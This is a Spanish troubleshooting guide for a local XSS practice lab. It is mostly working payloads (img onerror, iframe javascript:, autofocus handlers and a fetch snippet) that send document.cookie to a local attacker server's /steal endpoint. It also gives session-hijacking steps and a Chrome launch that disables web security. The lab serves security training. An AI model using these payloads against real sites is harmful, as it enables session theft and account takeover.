# 🔧 Troubleshooting - Problemas Comunes

## 🚨 Las cookies NO llegan al panel del atacante

### Causa 1: Servidores no están corriendo
```bash
# Verificar
lsof -i :3000 -i :4000 | grep LISTEN

# Si no ves nada, iniciar
./start-lab.sh
```

### Causa 2: Payload con error de sintaxis

**IMPORTANTE:** Los tags `<script>` NO funcionan en este lab porque usa `innerHTML`.

#### ✅ PAYLOADS CORRECTOS:
```html
<!-- Opción 1: Image con onerror (recomendado) -->
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">

<!-- Opción 2: Template literals (más limpio) -->
<img src=x onerror=fetch(`http://localhost:4000/steal?c=${document.cookie}`)>

<!-- Opción 3: Iframe con javascript: -->
<iframe src="javascript:fetch('http://localhost:4000/steal?c='+document.cookie)">

<!-- Opción 4: Input con autofocus -->
<input autofocus onfocus="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

#### ❌ NO FUNCIONAN (innerHTML bloquea <script>):
```html
<script>alert(1)</script>
<script>fetch(...)</script>
```

### Causa 3: No estás logueado
El XSS funciona, pero no hay cookie para robar.

**Solución:**
1. Inicia sesión primero: `admin:admin123`
2. LUEGO inyecta el XSS
3. Verifica que tienes cookie: Abre DevTools → Application → Cookies

### Causa 4: Panel no actualizado
**Solución:**
- Activa "Auto-refresh" en el panel
- O recarga manualmente (F5)

---

## 🔍 El XSS no se ejecuta

### Stored XSS - Comentarios

#### Problema: El script se ve como texto
**Causa:** El navegador está escapando el HTML.

**Solución:** El laboratorio NO escapa (es vulnerable). Si ves el script como texto, verifica:
1. ¿Estás en la sección correcta? (tab "Comentarios")
2. ¿Recargaste la página después de publicar?
3. Abre la consola (F12) y busca errores

#### Payload recomendado para comentarios:
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Reflected XSS - URL

#### Problema: Error de sintaxis
**Causa:** Comillas mal escapadas en la URL.

**Solución:** Usa event handlers:
```
http://localhost:3000/error?message=<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Reflected XSS - Búsqueda

#### Problema: No se ejecuta en búsqueda
**Causa:** El campo de búsqueda requiere submit del form.

**Pasos correctos:**
1. Ve al tab "Búsqueda"
2. Escribe el payload: `<img src=x onerror=alert(1)>`
3. Presiona "Buscar"
4. El XSS se ejecuta en los resultados

---

## 🌐 Errores de CORS

### Error en consola:
```
Access to fetch at 'http://localhost:4000/steal' from origin 'http://localhost:3000' 
has been blocked by CORS policy
```

**Causa:** El servidor atacante tiene CORS deshabilitado.

**Solución:** El servidor YA tiene CORS habilitado. Si ves este error:

1. **Verifica que el servidor atacante está corriendo:**
   ```bash
   curl http://localhost:4000/panel.html
   ```

2. **Reinicia el servidor atacante:**
   ```bash
   cd attacker-server
   node server.js
   ```

3. **Verifica el código** en `attacker-server/server.js`:
   ```javascript
   app.use(cors()); // Esta línea debe existir
   ```

---

## 🍪 Problemas con Cookies

### Cookie no aparece en DevTools

**Verificar:**
1. Abre DevTools (F12)
2. Application → Cookies → http://localhost:3000
3. Deberías ver `sessionId`

**Si no aparece:**
- No iniciaste sesión
- La sesión expiró (recarga y vuelve a loguearte)

### Cookie robada pero session hijacking falla

**Causa:** SessionId inválida o expirada.

**Solución:**
1. Verifica que copiaste la sessionId completa
2. La sesión original debe seguir activa
3. Si pasó mucho tiempo, roba la cookie de nuevo

---

## 🖥️ Problemas de Navegador

### Chrome bloquea el XSS

**Chrome XSS Auditor:**
Chrome tiene protecciones contra XSS reflejado.

**Solución:**
1. Usa Firefox para practicar (recomendado)
2. O usa Chrome sin auditor (solo para laboratorio):
   ```bash
   # macOS
   open -a "Google Chrome" --args --disable-xss-auditor --disable-web-security --user-data-dir=/tmp/chrome
   ```

### Script no se ejecuta - Content Security Policy

**Síntoma:** Ves este error en consola:
```
Refused to execute inline script because it violates the following 
Content Security Policy directive
```

**Causa:** El laboratorio NO tiene CSP implementado. Si ves esto:
- Verifica que estás en `localhost:3000` (no otro dominio)
- Verifica que no tienes extensiones bloqueando scripts

---

## 🔄 Panel del Atacante

### Panel siempre muestra "No hay cookies"

**Checklist:**
1. ¿El servidor atacante está corriendo?
   ```bash
   lsof -i :4000 | grep LISTEN
   ```

2. ¿El payload llegó al servidor?
   - Mira la consola donde ejecutaste el servidor atacante
   - Deberías ver: `🚨 COOKIE ROBADA!`

3. ¿Activaste auto-refresh?
   - Click en "⏱️ Auto-refresh: OFF" para activar

4. Prueba manual:
   ```bash
   curl http://localhost:4000/api/stolen
   ```

### Auto-refresh no funciona

**Solución:**
1. Desactiva y reactiva auto-refresh
2. O recarga el panel manualmente (F5)

---

## 🧪 Test de Diagnóstico Rápido

Ejecuta este script para verificar todo:

```bash
./test-flow.sh
```

O manualmente:

```bash
# 1. Servidores corriendo
lsof -i :3000 -i :4000 | grep LISTEN

# 2. Test endpoint de robo
curl -X POST http://localhost:4000/steal \
  -H "Content-Type: application/json" \
  -d '{"cookie":"test=123","url":"http://test.com"}'

# 3. Ver cookies robadas
curl http://localhost:4000/api/stolen

# 4. Acceder a las apps
open http://localhost:3000
open http://localhost:4000/panel.html
```

---

## 📝 Debugging con Console

### Ver qué está pasando

Abre DevTools (F12) en la app vulnerable y ejecuta:

```javascript
// 1. Ver tu cookie actual
console.log(document.cookie);

// 2. Probar fetch manualmente
fetch('http://localhost:4000/steal', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({
    cookie: document.cookie,
    url: window.location.href
  })
}).then(r => console.log('✅ Cookie enviada!'))
  .catch(e => console.error('❌ Error:', e));

// 3. Ver errores de red
// DevTools → Network → Filtra por "steal"
```

---

## 🚀 Reinicio Completo

Si nada funciona, reinicia todo:

```bash
# 1. Detener todo
./stop-lab.sh

# O manualmente:
lsof -ti:3000 | xargs kill -9
lsof -ti:4000 | xargs kill -9

# 2. Limpiar
rm -rf vulnerable-app/node_modules
rm -rf attacker-server/node_modules
rm .lab-pids

# 3. Reinstalar
cd vulnerable-app && npm install
cd ../attacker-server && npm install

# 4. Iniciar de nuevo
cd ..
./start-lab.sh
```

---

## ❓ Preguntas Frecuentes

### ¿Por qué veo "CORS policy" en la consola?
El navegador está bloqueando el request. El servidor atacante debe tener:
```javascript
app.use(cors()); // Ya está en el código
```

### ¿Funciona en todos los navegadores?
Sí, pero Firefox es el más permisivo para practicar. Chrome tiene más protecciones.

### ¿Se guardan las cookies entre reinicios?
No. Todo está en memoria. Si reinicias el servidor, se pierden.

### ¿Puedo usar HTTPS?
Localmente solo HTTP. Para HTTPS necesitarías certificados SSL.

---

## 📞 Sigue sin funcionar?

1. **Lee los logs del servidor:**
   - Mira la terminal donde ejecutaste `./start-lab.sh`
   - Busca mensajes de error

2. **Verifica con curl:**
   ```bash
   # Test básico
   curl -v http://localhost:3000
   curl -v http://localhost:4000
   ```

3. **Revisa el código:**
   - `vulnerable-app/server.js` - Endpoints del backend
   - `attacker-server/server.js` - Endpoint de robo
   - Busca modificaciones accidentales

4. **Versión de Node.js:**
   ```bash
   node --version
   # Debe ser v14 o superior
   ```

---

**¿Necesitas más ayuda?** Describe exactamente:
1. Qué payload estás usando
2. Qué ves en la consola del navegador (F12)
3. Qué ves en la terminal del servidor
4. Capturas de pantalla si es posible
